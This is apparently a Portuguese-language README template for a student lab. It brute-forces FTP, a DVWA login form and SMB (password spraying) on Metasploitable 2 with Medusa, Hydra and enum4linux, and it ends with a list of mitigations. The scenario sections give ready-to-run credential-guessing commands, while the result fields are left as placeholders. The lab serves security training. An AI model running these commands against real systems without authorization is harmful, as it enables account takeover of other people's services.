# Laboratório de Ataques de Força Bruta — Kali Linux + Medusa

Simulação de ataques de força bruta em FTP, formulário web (DVWA) e SMB (password spraying), usando Kali Linux + Medusa contra Metasploitable 2, em ambiente de rede isolada.

> ⚠️ Laboratório isolado, apenas para fins educacionais. Nunca execute esses testes contra sistemas sem autorização explícita.

## Estrutura

```
.
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
├── scripts/
│   └── smb_spray.sh
└── images/
    ├── topologia.png
    ├── ftp-resultado.png
    ├── dvwa-resultado.png
    └── smb-resultado.png
```

## Ambiente

- Kali Linux (atacante) e Metasploitable 2 (alvo) em VirtualBox, rede interna (host-only).
- DVWA rodando dentro do Metasploitable 2.

**IP do Metasploitable 2:** `___________`
**IP do Kali Linux:** `___________`

> 📸 `/images/topologia.png`

## Cenário 1 — Força bruta em FTP

```bash
medusa -h <IP_metasploitable> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp
```

**Resultado:**
```
[colar output aqui]
```
> 📸 `/images/ftp-resultado.png`

## Cenário 2 — Formulário web (DVWA)

Nível de segurança do DVWA: **Low**.

```bash
medusa -h <IP_dvwa> -U wordlists/users.txt -P wordlists/passwords.txt -M http \
  -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY_SIGNAL:"Username and/or password incorrect" \
  -T 4
```

Alternativa (Hydra):
```bash
hydra -L wordlists/users.txt -P wordlists/passwords.txt <IP_dvwa> http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=<valor>; security=low"
```

**Resultado:**
```
[colar output aqui]
```
> 📸 `/images/dvwa-resultado.png`

## Cenário 3 — Password spraying em SMB

Enumeração de usuários:
```bash
enum4linux -a <IP_metasploitable>
```

Spraying:
```bash
chmod +x scripts/smb_spray.sh
./scripts/smb_spray.sh <IP_metasploitable> wordlists/users_enumerados.txt
```

**Resultado:**
```
[colar output aqui]
```
> 📸 `/images/smb-resultado.png`

## Resumo dos resultados

| Serviço | Método | Credencial comprometida | Tempo aproximado |
|---|---|---|---|
| FTP | Força bruta | | |
| DVWA | Automação de formulário | | |
| SMB | Password spraying | | |

## Mitigações

- Bloqueio de conta após N tentativas (lockout policy)
- Rate limiting / Fail2ban
- MFA onde possível
- Desabilitar SMBv1 e sessões nulas
- Políticas de senha forte + CAPTCHA em formulários
- Monitoramento de logs / SIEM
- Segmentação de rede para serviços administrativos

## Conclusões

> [reflexões pessoais sobre o laboratório]
